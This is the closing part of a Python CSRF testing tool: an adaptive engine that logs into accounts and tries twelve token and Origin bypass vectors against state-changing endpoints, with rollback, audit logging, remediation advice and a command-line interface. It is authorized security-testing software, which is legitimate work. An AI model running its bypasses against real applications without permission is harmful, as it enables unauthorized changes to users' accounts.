            self._history.append(result)
            self._vectors_tried.add(result.vector)

    def record_many(self, results: List[VictimBypassResult]) -> None:
        for r in results:
            self.record(r)

    def next_vectors(self) -> List[str]:
        all_vecs = [
            "token_omission",
            "token_empty",
            "token_mutation",
            "token_reuse_stale",
            "token_cross_endpoint",
            "json_content_type",
            "charset_bypass",
            "multipart_bypass",
            "null_origin",
            "spoofed_origin",
            "header_case",
            "method_override",
        ]
        tried = set()
        for v in self._vectors_tried:
            for family in all_vecs:
                if v.startswith(family):
                    tried.add(family)
        return [v for v in all_vecs if v not in tried]


# ──────────────────────────────────────────────────────────────────────────────
# §20.7  CRITICAL WORKFLOW & BASELINE MAPPER
# ──────────────────────────────────────────────────────────────────────────────

@dataclass
class CriticalWorkflow:
    name:            str
    path:            str
    method:          str
    base_data:       Dict[str, Any]
    token_field:     str
    token_location:  str
    valid_token:     str
    state_endpoints: List[str]
    before_snapshots:List[StateSnapshot]


class BaselineWorkflowMapper:
    """
    Discovers state-changing endpoints and maps them to workflows with baseline credentials.
    """
    _CRITICAL_PATH_RE = re.compile(
        r"(update|change|delete|transfer|settings|admin|password|email|profile|save)",
        re.IGNORECASE
    )

    def __init__(self, victim: VictimContext, cfg: ScanConfig):
        self._victim    = victim
        self._cfg       = cfg
        self._state_eps = list(cfg.victim_state_eps or [])

    def _infer_base_data(self, html: str) -> Dict[str, Any]:
        data = {}
        if not html:
            return data
        m_iter = re.finditer(r'<input\s+[^>]*name=["\']([^"\']+)["\'][^>]*value=["\']([^"\']*)["\']', html, re.IGNORECASE)
        if m_iter:
            for m in m_iter:
                name, val = m.group(1), m.group(2) or ""
                if name.lower() not in _TOKEN_FIELD_NAMES:
                    data[name] = val or "csrftest"
        else:
            from bs4 import BeautifulSoup
            soup = BeautifulSoup(html, "html.parser")
            for inp in soup.find_all("input"):
                name = inp.get("name", "")
                val  = inp.get("value", "")
                itype= inp.get("type", "text").lower()
                if name and itype not in ("submit", "button", "image", "reset"):
                    if name.lower() not in _TOKEN_FIELD_NAMES:
                        data[name] = val or "csrftest"
        return data

    def discover(self, endpoints: List["Endpoint"]) -> List[CriticalWorkflow]:
        """
        From a list of discovered endpoints, identify high-value POST endpoints
        and build CriticalWorkflow objects with baseline state.
        """
        workflows: List[CriticalWorkflow] = []
        seen: Set[str] = set()

        candidate_paths = [ep.url for ep in endpoints
                           if ep.method.upper() in ("POST", "PUT", "PATCH", "DELETE")
                           and self._CRITICAL_PATH_RE.search(ep.url)]

        # Deduplicate
        candidate_paths = [u for u in candidate_paths if u not in seen and not seen.add(u)]  # type: ignore

        if not candidate_paths:
            # Fallback: try commonly known state-changing paths
            candidate_paths = [
                self._cfg.target + path for path in
                ["/api/profile/update", "/api/transfer", "/api/settings",
                 "/api/password/change", "/api/email/change",
                 "/account/update", "/user/update", "/settings/save"]
            ]

        for url in candidate_paths[:15]:   # Cap to avoid budget drain
            parsed = urlparse(url)
            path   = parsed.path

            # GET the form page to capture token + infer fields
            form_url = url.rsplit("/", 1)[0] if not url.endswith("/") else url
            try:
                form_resp = self._victim.session.get(
                    url, timeout=self._cfg.timeout, allow_redirects=True,
                )
                html = form_resp.text or ""
            except Exception:
                html = ""

            ta = _extract_tokens(type("_R", (), {"text": html, "headers": {}, "cookies": {}})())

            token_location = "none"
            token_field    = ""
            valid_token    = ""

            if ta.present and ta.value:
                token_field    = ta.name or "csrf_token"
                valid_token    = ta.value
                token_location = ta.location or "form_field"

            base_data = self._infer_base_data(html)
            if valid_token:
                base_data[token_field] = valid_token

            # Capture baseline state
            before_snaps: List[StateSnapshot] = []
            for ep in self._state_eps[:5]:
                try:
                    snap = StateSnapshot.capture(self._victim, ep)
                    before_snaps.append(snap)
                except Exception:
                    pass

            workflows.append(CriticalWorkflow(
                name            = path.strip("/").replace("/", "_") or "unknown",
                path            = path,
                method          = "POST",
                base_data       = base_data,
                token_field     = token_field,
                token_location  = token_location,
                valid_token     = valid_token,
                state_endpoints = self._state_eps[:5],
                before_snapshots= before_snaps,
            ))

        ok(f"BaselineWorkflowMapper: {len(workflows)} critical workflow(s) mapped")
        return workflows


# ─────────────────────────────────────────────────────────────────────────────
# §20.8  VICTIM-CENTRIC ORCHESTRATOR
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class VictimCentricFinding:
    finding_id:     str
    endpoint_url:   str
    http_method:    str
    attack_vector:  str
    severity:       str
    confirmed:      bool
    confidence:     int
    curl_poc:       str
    state_before:   Dict[str, Any]
    state_after:    Dict[str, Any]
    semantic_delta: Dict[str, Any]
    transaction_ids:Dict[str, str]
    evidence_method:str
    remediation:    str
    cvss_score:     float
    rolled_back:    bool = False

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)


def _vc_remediation(vector: str) -> str:
    _MAP = {
        "token_omission":     "Require CSRF token on ALL state-changing requests. Reject if absent.",
        "token_empty":        "Validate token is non-empty and matches server-side stored value.",
        "token_mutation":     "Use constant-time comparison; reject any token not matching exactly.",
        "token_reuse_stale":  "Implement per-request token rotation; invalidate after single use.",
        "token_cross_endpoint": "Scope tokens to specific endpoint/action; reject cross-endpoint reuse.",
        "json_content_type":  "Apply CSRF middleware to JSON endpoints; don't exempt by Content-Type.",
        "charset_bypass":     "Normalize Content-Type before parsing; reject unknown charsets.",
        "multipart_bypass":   "Apply CSRF validation to multipart/form-data requests.",
        "null_origin":        "Reject requests with Origin: null; never treat it as trusted.",
        "spoofed_origin":     "Validate Origin against a strict whitelist; reject cross-origin requests.",
        "header_case":        "Use case-insensitive comparison consistently; normalize header names.",
        "method_override":    "Disable _method override; apply CSRF checks based on logical operation, not HTTP method.",
    }
    for key, rem in _MAP.items():
        if vector.startswith(key):
            return rem
    return "Implement synchronised CSRF tokens with SameSite=Strict session cookies."


class VictimCentricOrchestrator:
    """
    Phase 7 — Victim-Centric Exploitation Engine.

    Flow:
      0. Safety guardrails (staging/account check)
      1. Build victim session (real auth + MFA)
      2. Discover & map critical workflows (baseline state)
      3. Run 12-vector bypass engine per workflow
      4. Adaptive retry until all vectors exhausted / exploit found
      5. Forensic state verification (5-method confirmation)
      6. Rollback state changes
      7. Output victim-centric report (JSON + markdown)
    """

    def __init__(self, cfg: ScanConfig):
        self._cfg     = cfg
        self._sid     = cfg.scan_id
        audit_path    = os.path.join(cfg.output_dir, f"csrf_audit_{self._sid}.ndjson")
        self._guards  = SafetyGuardrails(cfg, audit_path)
        self._findings: List[VictimCentricFinding] = []

    def run(self) -> str:
        phase_header(7, "VICTIM-CENTRIC EXPLOITATION ENGINE")

        # ── 0. Safety checks ─────────────────────────────────────────────────
        try:
            self._guards.verify_environment()
        except RuntimeError as exc:
            err(str(exc)); return ""

        # ── 1. Authenticate victim ────────────────────────────────────────────
        mfa = _build_mfa_provider(self._cfg)
        victim = VictimContext(self._cfg, mfa)
        if not victim.authenticate():
            err("Victim authentication failed — cannot proceed with victim-centric phase")
            return ""

        # Safety check on account
        try:
            self._guards.verify_test_account(victim.profile.email, victim.profile.username)
        except RuntimeError as exc:
            err(str(exc)); return ""

        # Optional: secondary victim for cross-user tests
        victim2: Optional[VictimContext] = None
        if self._cfg.victim_alt_cred:
            try:
                with open(self._cfg.victim_alt_cred) as f:
                    alt = json.load(f)
                creds2 = alt.get("credentials", alt)
                alt_cfg = copy.copy(self._cfg)
                alt_cfg.victim_username = creds2.get("username", "")
                alt_cfg.victim_password = creds2.get("password", "")
                victim2 = VictimContext(alt_cfg, None)
                if not victim2.authenticate():
                    warn("Secondary victim auth failed — cross-user tests skipped")
                    victim2 = None
            except Exception as exc:
                warn(f"Could not load alt cred file: {exc}")

        # ── 2. Discover critical workflows ────────────────────────────────────
        # Pull endpoints from ScanOrchestrator output if available; else use
        # a lightweight discovery approach using BaseLine state endpoints +
        # common paths.
        finder_eps: List[Any] = []
        for path in (self._cfg.victim_state_eps or []):
            finder_eps.append(type("_EP", (), {
                "url": urljoin(self._cfg.target.rstrip("/") + "/", path.lstrip("/")),
                "method": "POST",
            })())

        mapper = BaselineWorkflowMapper(victim, self._cfg)
        workflows = mapper.discover(finder_eps)  # type: ignore

        if not workflows:
            warn("No critical workflows discovered — add --victim-state-ep or --endpoints to guide discovery")

        # ── 3–4. Run bypass engine with adaptive retry ────────────────────────
        state_eps = list(self._cfg.victim_state_eps or [])

        for wf in workflows:
            info(f"Testing workflow: {wf.name} [{wf.path}]")
            verifier = ForensicStateVerifier(victim, state_eps)
            bypass   = VictimBypassEngine(victim, verifier, self._cfg)
            retester = AdaptiveRetester(self._cfg.victim_max_iter)

            iteration = 0
            while iteration < self._cfg.victim_max_iter and not retester.found_exploit:
                next_vecs = retester.next_vectors()
                if not next_vecs:
                    vprint("All vector families exhausted or blocked")
                    break

                vec = next_vecs[0]
                vprint(f"  [iter {iteration+1}] trying vector family: {vec}")

                before = wf.before_snapshots or [
                    StateSnapshot.capture(victim, ep)
                    for ep in state_eps[:3]
                ]

                if vec == "token_omission":
                    r = bypass.v01_token_omission(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r)
                    self._record_attempt(r, wf)

                elif vec == "token_empty":
                    if wf.token_field:
                        r = bypass.v02_token_empty(wf.path, wf.base_data, wf.token_field, before)
                        retester.record(r); self._record_attempt(r, wf)

                elif vec == "token_mutation" and wf.valid_token and wf.token_field:
                    rs = bypass.v03_token_mutations(
                        wf.path, wf.base_data, wf.token_field, wf.valid_token, before)
                    retester.record_many(rs)
                    for r in rs: self._record_attempt(r, wf)

                elif vec == "token_reuse_stale" and wf.valid_token and wf.token_field:
                    r = bypass.v04_token_reuse_old(
                        wf.path, wf.base_data, wf.token_field, wf.valid_token, before)
                    retester.record(r); self._record_attempt(r, wf)

                elif vec == "token_cross_endpoint" and wf.token_field:
                    # Harvest a token from a different endpoint
                    profile_path = self._cfg.victim_profile_paths[0] if self._cfg.victim_profile_paths else "/api/me"
                    other_token = victim.fresh_csrf_token(profile_path)
                    if not other_token:
                        other_token = victim.fresh_csrf_token("/")
                    if other_token:
                        r = bypass.v05_token_cross_endpoint(
                            wf.path, wf.base_data, wf.token_field, other_token, before)
                        retester.record(r); self._record_attempt(r, wf)

                elif vec == "json_content_type":
                    r = bypass.v06_json_content_type(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r); self._record_attempt(r, wf)

                elif vec == "charset_bypass":
                    r = bypass.v07_content_type_charset(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r); self._record_attempt(r, wf)

                elif vec == "multipart_bypass":
                    r = bypass.v08_multipart_bypass(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r); self._record_attempt(r, wf)

                elif vec == "null_origin":
                    r = bypass.v09_null_origin(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r); self._record_attempt(r, wf)

                elif vec == "spoofed_origin":
                    r = bypass.v10_spoofed_origin(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r); self._record_attempt(r, wf)

                elif vec == "header_case" and wf.valid_token:
                    header_name = "X-CSRF-Token"
                    rs = bypass.v11_header_case_manipulation(
                        wf.path, wf.base_data, header_name, wf.valid_token, before, wf.token_field)
                    retester.record_many(rs)
                    for r in rs: self._record_attempt(r, wf)

                elif vec == "method_override":
                    r = bypass.v12_method_override(wf.path, wf.base_data, before, wf.token_field)
                    retester.record(r); self._record_attempt(r, wf)

                iteration += 1

            # Log summary per workflow
            confirmed = [r for r in retester.successes]
            if confirmed:
                found(f"EXPLOIT CONFIRMED: {wf.name} via {confirmed[0].vector} "
                      f"(confidence={confirmed[0].evidence.confidence if confirmed[0].evidence else '?'}%)")
            else:
                info(f"No bypass found for {wf.name} after {iteration} iterations "
                     f"({len(retester.history)} attempts)")

        # ── 5. Rollback ───────────────────────────────────────────────────────
        rolled = 0
        if self._cfg.victim_rollback and self._findings:
            info("Initiating state rollback...")
            rolled = self._guards.execute_rollbacks(victim.session, self._cfg.target,
                                                    self._cfg.timeout)
            info(f"Rollback: {rolled} operation(s) undone")

        # Mark rollback status
        for f in self._findings:
            if f.confirmed:
                f.rolled_back = (rolled > 0)

        # ── 6. Output ─────────────────────────────────────────────────────────
        return self._write_reports()

    def _record_attempt(self, result: VictimBypassResult, wf: "CriticalWorkflow") -> None:
        """Convert a bypass result into a VictimCentricFinding and register rollback."""
        ev = result.evidence
        if ev is None:
            return

        fid = f"VC-{uuid.uuid4().hex[:8].upper()}"
        finding = VictimCentricFinding(
            finding_id     = fid,
            endpoint_url   = result.endpoint_url,
            http_method    = result.http_method,
            attack_vector  = result.vector,
            severity       = result.severity,
            confirmed      = result.confirmed,
            confidence     = ev.confidence,
            curl_poc       = result.curl_poc,
            state_before   = ev.state_before,
            state_after    = ev.state_after,
            semantic_delta = ev.semantic_delta,
            transaction_ids= ev.transaction_ids,
            evidence_method= ev.evidence_method,
            remediation    = _vc_remediation(result.vector),
            cvss_score     = (8.1 if result.severity == "CRITICAL" else
                              6.5 if result.severity == "HIGH" else 4.3),
        )
        self._findings.append(finding)

        # Audit entry
        self._guards.log(AuditEntry(
            timestamp    = now_iso(),
            action       = f"bypass_attempt:{result.vector}",
            endpoint     = wf.path,
            vector       = result.vector,
            data_sent    = result.payload,
            response_status = result.response_status,
            state_changed= result.confirmed,
            rolled_back  = False,
            evidence     = {"confidence": ev.confidence, "method": ev.evidence_method},
        ))

        # Register rollback op if confirmed
        if result.confirmed:
            self._guards.register_rollback({
                "endpoint": wf.path,
                "method":   "POST",
                "data":     wf.base_data,   # restore original values
                "headers":  {},
            })

    def _write_reports(self) -> str:
        """Write JSON + HTML reports. Returns JSON path."""
        confirmed  = [f for f in self._findings if f.confirmed]
        candidates = [f for f in self._findings if not f.confirmed]

        # Build doc for HTML/JSON report
        doc = {
            "report_type":      "CSRF Victim-Centric Security Assessment",
            "generated_at":     now_iso(),
            "scan_metadata": {
                "tool":            f"{TOOL_NAME} v{VERSION}",
                "scan_id":         self._sid,
                "target":          self._cfg.target,
                "timestamp_start": now_iso(),
                "timestamp_end":   now_iso(),
                "duration_seconds": 0.0,
                "total_requests":  len(self._findings),
                "budget_mode":     "victim-centric",
            },
            "executive_summary": {
                "risk_score":         min(len(confirmed) * 20, 100),
                "risk_level":         ("CRITICAL" if len(confirmed) >= 3 else
                                       "HIGH"     if len(confirmed) >= 1 else "LOW"),
                "confirmed_vulns":    len(confirmed),
                "probable_vulns":     0,
                "exploit_chains":     0,
                "endpoints_at_risk":  len({f.endpoint_url for f in confirmed}),
                "key_findings":       [f.remediation[:150] for f in confirmed[:5]] if confirmed else ["No bypasses found"],
                "business_impact":    ["Account takeover / state change via authenticated bypasses"],
            },
            "target_profile": {
                "framework":         "generic",
                "protection_model":  "victim-centric",
            },
            "discovery": {
                "endpoints_discovered": len(self._findings),
                "endpoints_scanned":    len(self._findings),
            },
            "summary": {
                "total_findings":  len(confirmed),
                "confirmed":       len(confirmed),
                "probable":        0,
                "candidates":      len(candidates),
                "signals_fired":   len(self._findings),
                "fp_filtered":     0,
                "correlations":    0,
            },
            "confirmed_findings":  [
                {
                    "vulnerability_type": f.attack_vector,
                    "severity":         f.severity,
                    "confidence_score": f.confidence,
                    "target_url":       f.endpoint_url,
                    "http_method":      f.http_method or "POST",
                    "parameter":        "N/A",
                    "technique":        f.attack_vector,
                    "description":      f"Confirmed authenticated bypass via {f.attack_vector}. "
                                        f"Evidence: {f.evidence_method}.",
                    "impact_scenario":  f"Victim authenticated CSRF bypass via {f.attack_vector}",
                    "proof_of_concept": f.curl_poc,
                    "verification_steps": [
                        "1. Authenticate with victim credentials",
                        f"2. Execute bypass vector: {f.attack_vector}",
                        "3. Verify state-change on server side"
                    ],
                    "remediation":      f.remediation,
                    "cvss_score":       f.cvss_score,
                    "cvss_vector":      "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
                } for f in confirmed
            ],
            "probable_findings":   [],
            "exploit_chains":      [],
            "token_enforcement":   [],
            "remediation_guide":   [
                {
                    "title": "Enforce Cryptographic Antiforgery Tokens",
                    "description": "Ensure the application generates and strictly validates cryptographically strong, unique anti-CSRF tokens for all state-changing endpoints."
                }
            ],
        }

        # Write JSON findings report
        json_path = os.path.join(
            self._cfg.output_dir, f"csrf_findings_{self._sid}.json"
        )
        with open(json_path, "w") as fh:
            json.dump(doc, fh, indent=2, default=str)

        # Write HTML findings report
        html_path = os.path.join(
            self._cfg.output_dir, f"csrf_findings_{self._sid}.html"
        )
        with open(html_path, "w", encoding="utf-8") as fh:
            fh.write(ClientReportBuilder._to_html(doc))

        # ── Console summary ───────────────────────────────────────────────────
        phase_summary_box(
            "VICTIM-CENTRIC ENGINE RESULTS",
            [
                ("Target",        self._cfg.target),
                ("Victim User",   self._cfg.victim_username),
                ("Total Attempts", str(len(self._findings))),
                ("Confirmed Exploits", color(str(len(confirmed)),
                                            C.BRED+C.BOLD if confirmed else C.BGREEN+C.BOLD)),
                ("Critical",      str(sum(1 for f in confirmed if f.severity=="CRITICAL"))),
                ("Rollback Ops",  str(len(self._guards.audit_entries))),
                ("JSON Report",   json_path),
                ("HTML Report",   html_path),
            ],
            col = C.BRED if confirmed else C.BGREEN
        )

        return json_path


# ═══════════════════════════════════════════════════════════════════════════════
# §19  CLI
# ═══════════════════════════════════════════════════════════════════════════════

def _parse_args() -> argparse.Namespace:
    description_text = (
        f"{TOOL_NAME} v{VERSION} — Autonomous Adaptive CSRF Detection & Victim-Centric Exploitation Engine\n\n"
        "Operating Modes:\n"
        "  1. Passive Validation Mode (--passive-validation):\n"
        "     Runs strictly offline/passively. Parses OpenAPI/Swagger/JSON endpoints specifications and\n"
        "     runs structural & signature analysis (T1 checks) without sending any active network requests.\n"
        "     Prerequisites: none.\n\n"
        "  2. Active Session Replay Mode (Default / --no-active-replay to disable):\n"
        "     Queries target endpoints, builds volatility-calibrated baselines, and sends active bypass replays\n"
        "     (T2/T3/T4 network requests) to statistically verify CSRF vulnerability depth.\n"
        "     Prerequisites: target connectivity, (optional) auth session credentials/cookies/headers.\n\n"
        "  3. Victim-Centric Exploitation Mode (--victim-mode):\n"
        "     Authenticates a real victim session (handling multi-step flows, MFA, etc.) and performs\n"
        "     end-to-end state change verification via dual-session replay and semantic state comparison.\n"
        "     Prerequisites: --victim-user and --victim-pass (or --cred-file), --victim-state-ep (to monitor state),\n"
        "     --victim-profile-path (to verify session)."
    )
    p = argparse.ArgumentParser(
        prog="csrf_agent",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=description_text
    )
    p.add_argument("target", help="Target base URL")
    auth = p.add_argument_group("Authentication")
    auth.add_argument("--auth-url",   metavar="URL")
    auth.add_argument("--auth-data",  metavar="k=v&k=v")
    auth.add_argument("--cookies",    metavar="name=val;...")
    auth.add_argument("--jwt",        metavar="TOKEN", help="JWT authentication token (sets a cookie named 'token')")
    auth.add_argument("--headers",    metavar="K:V,K:V")
    auth.add_argument(
        "--cred-file", metavar="FILE",
        help="JSON file with {'credentials': {'username': '...', 'password': '...'}} "
             "for victim-session authentication. Values masked in all output.",
    )
    scan = p.add_argument_group("Scan Control")
    scan.add_argument("--endpoints",  metavar="FILE",   dest="endpoints_file")
    scan.add_argument("--threads",    type=int,         default=4)
    scan.add_argument("--timeout",    type=float,       default=12.0)
    scan.add_argument("--depth",      type=int,         default=3)
    scan.add_argument("--rate-limit", type=float,       default=3.0, dest="rps")
    scan.add_argument("--budget",     type=int,         default=300, dest="request_budget")
    scan.add_argument("--proxy",      metavar="URL")
    scan.add_argument("--verify-ssl", action="store_true")
    scan.add_argument("--force-scan", action="store_true")
    scan.add_argument("--replay-count",type=int,        default=5, dest="replay_count")
    scan.add_argument("--attacker-origin", default="https://evil.attacker-csrf-test.com")
    scan.add_argument("--crawl-limit", type=int,        default=100, dest="crawl_limit")
    scan.add_argument("--token-field-names", metavar="NAMES", default="", dest="token_field_names",
                      help="Comma-separated additional CSRF token field names to monitor dynamically")
    out = p.add_argument_group("Output")
    out.add_argument("--output-dir",  default=".")
    out.add_argument("--findings",    default="csrf_findings.json", dest="findings_file")
    out.add_argument("--audit",       default="csrf_audit.ndjson", dest="audit_file")
    out.add_argument("--output-format",choices=["json","sarif"], default="json", dest="output_format")
    out.add_argument("--min-confidence", type=int, default=0)
    out.add_argument("--no-status",   action="store_true", dest="no_status")
    out.add_argument("-v","--verbose", action="store_true")
    out.add_argument("-q","--quiet",   action="store_true")
    # ── v2.0 arguments ────────────────────────────────────────────────────────
    v2 = p.add_argument_group("v2.0 Enhancements")
    v2.add_argument(
        "--openapi-url", metavar="URL", default=None, dest="openapi_url",
        help="OpenAPI/Swagger spec URL (v2.0: auto-discovers common paths too)")
    v2.add_argument(
        "--no-js-mine", action="store_false", dest="js_mine", default=True,
        help="Disable JavaScript API endpoint mining (v2.0)")
    v2.add_argument(
        "--high-criticality", action="store_true", dest="high_criticality", default=False,
        help="Enable Mode D budget for financial/healthcare/auth apps (ep×50 requests, v2.0)")
    v2.add_argument(
        "--framework-depth", type=int, default=3, dest="framework_depth",
        help="Framework detection probe depth 1-5 (v2.0, default: 3)")
    v2.add_argument(
        "--no-token-scope", action="store_false", dest="token_scope_test", default=True,
        help="Disable token scope cross-endpoint analysis (v2.0)")
    v2.add_argument(
        "--no-samesite-lax", action="store_false", dest="samesite_lax_test", default=True,
        help="Disable SameSite=Lax bypass testing (T5 tier, v2.0)")
    v2.add_argument(
        "--no-semantic-hash", action="store_false", dest="semantic_hash", default=True,
        help="Disable semantic content hashing — use raw hash instead (v2.0)")
    v2.add_argument(
        "--rest-probe-paths", metavar="PATHS", default="/api,/api/,/rest",
        dest="rest_probe_paths",
        help="Comma-separated API base paths to probe when all else fails (default: /api,/api/,/rest)")
    # ── v4.0 victim-centric arguments ─────────────────────────────────────────
    v4 = p.add_argument_group("v4.0 Victim-Centric Mode")
    v4.add_argument(
        "--victim-mode", action="store_true", dest="victim_mode", default=False,
        help="Enable victim-centric exploitation mode — real auth session + state verification")
    v4.add_argument(
        "--victim-user", metavar="USER", dest="victim_username", default="",
        help="Test account username (v4.0: victim session auth)")
    v4.add_argument(
        "--victim-pass", metavar="PASS", dest="victim_password", default="",
        help="Test account password — masked in all output (v4.0)")
    v4.add_argument(
        "--victim-mfa-secret", metavar="BASE32", dest="victim_mfa_secret", default="",
        help="TOTP secret (base32) for MFA-protected accounts (v4.0)")
    v4.add_argument(
        "--victim-mfa-type", choices=["totp","sms","email","manual"],
        dest="victim_mfa_type", default="totp",
        help="MFA provider type: totp|sms|email|manual (v4.0, default: totp)")
    v4.add_argument(
        "--victim-state-ep", metavar="PATH", action="append", dest="victim_state_eps",
        default=[], help="Additional GET endpoint to query for state verification (repeatable, v4.0)")
    v4.add_argument(
        "--victim-profile-path", metavar="PATH", action="append", dest="victim_profile_paths",
        default=[], help="Additional GET endpoint to query for victim profile discovery (repeatable, v4.0)")
    v4.add_argument(
        "--no-rollback", action="store_false", dest="victim_rollback", default=True,
        help="Disable state rollback after exploit verification (v4.0)")
    v4.add_argument(
        "--victim-max-iter", type=int, default=10, dest="victim_max_iter",
        help="Maximum adaptive retry iterations per endpoint (v4.0, default: 10)")
    v4.add_argument(
        "--allow-production", action="store_false", dest="victim_safe_only", default=True,
        help="Disable staging-only guard — DANGEROUS, use only with explicit authorization (v4.0)")
    v4.add_argument(
        "--victim-alt-cred", metavar="FILE", dest="victim_alt_cred", default=None,
        help="JSON cred file for secondary victim (cross-user CSRF tests, v4.0)")
    v4.add_argument(
        "--single-account", action="store_true", dest="single_account_mode", default=False,
        help="Simulate attacker session by cloning auth cookies but stripping auth headers (v4.0)")
    v4.add_argument(
        "--passive-validation", "--fallback", action="store_true", dest="passive_validation_mode", default=False,
        help="Fallback / passive validation mode: parse target specifications passively without network replay (v4.0)")
    v4.add_argument(
        "--no-active-replay", action="store_false", dest="active_session_replay_mode", default=True,
        help="Disable active session replay verification (v4.0)")
    return p.parse_args()


def _parse_kv(s: Optional[str], sep: str = ";", kvsep: str = "=") -> Dict[str, str]:
    if not s: return {}
    s_stripped = s.strip()
    if kvsep not in s_stripped:
        parts = s_stripped.split(".")
        if len(parts) == 3 and all(re.match(r"^[A-Za-z0-9_\-]+$", p) for p in parts):
            return {"token": s_stripped}
    return {p.split(kvsep, 1)[0].strip(): p.split(kvsep, 1)[1].strip()
            for p in s.split(sep) if kvsep in p}


def _parse_headers(s: Optional[str]) -> Dict[str, str]:
    if not s: return {}
    return {p.split(":", 1)[0].strip(): p.split(":", 1)[1].strip()
            for p in s.split(",") if ":" in p}


def main() -> int:
    global _VERBOSE, _QUIET
    args     = _parse_args()
    _VERBOSE = args.verbose
    _QUIET   = args.quiet
    if not _QUIET:
        tprint(f"\033[31m{BANNER}\033[0m")

    parsed_cookies = _parse_kv(getattr(args, "cookies", None))
    if getattr(args, "jwt", None):
        parsed_cookies["token"] = args.jwt

    cfg = ScanConfig(
        target          = urllib.parse.urlunparse(
                            urllib.parse.urlparse(args.target.rstrip("/"))._replace(fragment="")
                          ).rstrip("/") or args.target.split("#")[0].rstrip("/"),
        auth_url        = getattr(args, "auth_url", None),
        auth_data       = _parse_kv(getattr(args,"auth_data",None), "&"),
        cookies         = parsed_cookies,
        extra_headers   = _parse_headers(getattr(args,"headers",None)),
        proxy           = getattr(args,"proxy",None),
        verify_ssl      = args.verify_ssl,
        timeout         = int(args.timeout),
        rps             = args.rps,
        threads         = args.threads,
        depth           = args.depth,
        request_budget  = args.request_budget,
        endpoints_file  = args.endpoints_file,
        output_dir      = args.output_dir,
        findings_file   = args.findings_file,
        audit_file      = args.audit_file,
        output_format   = args.output_format,
        verbose         = args.verbose,
        quiet           = args.quiet,
        force_scan      = args.force_scan,
        min_confidence  = args.min_confidence,
        replay_count    = args.replay_count,
        attacker_origin = args.attacker_origin,
        crawl_limit     = args.crawl_limit,
        no_status       = args.no_status,
        cred_file       = getattr(args, "cred_file", None),
        # ── v2.0 fields ────────────────────────────────────────────────────
        openapi_url       = getattr(args, "openapi_url", None),
        js_mine           = getattr(args, "js_mine", True),
        high_criticality  = getattr(args, "high_criticality", False),
        framework_depth   = getattr(args, "framework_depth", 3),
        token_scope_test  = getattr(args, "token_scope_test", True),
        semantic_hash     = getattr(args, "semantic_hash", True),
        samesite_lax_test = getattr(args, "samesite_lax_test", True),
        rest_probe_paths  = [x.strip() for x in getattr(args, "rest_probe_paths", "").split(",") if x.strip()] or ["/api", "/api/", "/rest"],
        token_field_names = [x.strip() for x in getattr(args, "token_field_names", "").split(",") if x.strip()],
        # ── v4.0 victim-centric fields ─────────────────────────────────────
        victim_mode       = getattr(args, "victim_mode", False),
        victim_username   = getattr(args, "victim_username", ""),
        victim_password   = getattr(args, "victim_password", ""),
        victim_mfa_secret = getattr(args, "victim_mfa_secret", ""),
        victim_mfa_type   = getattr(args, "victim_mfa_type", "totp"),
        victim_state_eps  = getattr(args, "victim_state_eps", []),
        victim_profile_paths = getattr(args, "victim_profile_paths", []),
        victim_rollback   = getattr(args, "victim_rollback", True),
        victim_max_iter   = getattr(args, "victim_max_iter", 10),
        victim_safe_only  = getattr(args, "victim_safe_only", True),
        victim_alt_cred   = getattr(args, "victim_alt_cred", None),
        single_account_mode = getattr(args, "single_account_mode", False),
        passive_validation_mode = getattr(args, "passive_validation_mode", False),
        active_session_replay_mode = getattr(args, "active_session_replay_mode", True),
    )
    try:
        out = ScanOrchestrator(cfg).run()
        info(f"Output: {out}")
        # ── v4.0: Victim-centric phase runs after standard pipeline ────────
        if cfg.victim_mode:
            if not cfg.victim_username or not cfg.victim_password:
                warn("--victim-mode requires --victim-user and --victim-pass; skipping v4 phase")
            else:
                try:
                    vc_out = VictimCentricOrchestrator(cfg).run()
                    info(f"Victim-Centric Report: {vc_out}")
                except Exception as exc:
                    err(f"Victim-centric phase error: {exc}")
                    if _VERBOSE:
                        traceback.print_exc()
        return 0
    except KeyboardInterrupt:
        warn("\nScan interrupted."); return 130
    except Exception as exc:
        err(f"Fatal: {exc}")
        if _VERBOSE: traceback.print_exc()
        return 2


if __name__ == "__main__":
    sys.exit(main())
